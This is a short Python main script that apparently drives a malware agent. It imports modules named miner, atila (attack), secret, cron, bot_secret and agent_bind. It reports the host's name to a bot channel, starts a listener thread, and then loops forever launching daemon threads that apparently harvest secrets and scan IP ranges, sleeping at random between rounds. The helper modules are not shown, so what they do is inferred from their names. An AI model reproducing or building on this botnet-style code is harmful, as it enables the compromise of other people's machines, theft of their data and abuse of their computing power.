import  time , threading , random

from miner  import miner
from atila  import  get_range
from secret import secret
from cron import cron
from bot import bot_secret
from exec  import uname_n

from recv import agent_bind




def main() :
   

 machine_name = uname_n()
 msg_to_bot = f'agent {machine_name} get_ip  now ...' 
 bot_secret(msg_to_bot)

 agent_bin_func   = threading.Thread(target=agent_bind)
 agent_bin_func.start()




 while True:
  
  

  secret_func  = threading.Thread(target=secret, daemon=True)
  secret_func.start()

 # cron_func = threading.Thread(target=cron , daemon=True)
#  cron_func.start()

  get_range_func = threading.Thread(target=get_range , daemon=True)
  get_range_func.start()


 
   

  n_sleep = random.randint(1, 10)   
  print('sleep for ' + str(n_sleep))
  time.sleep(n_sleep)

  
#sleep random  num






main()

 




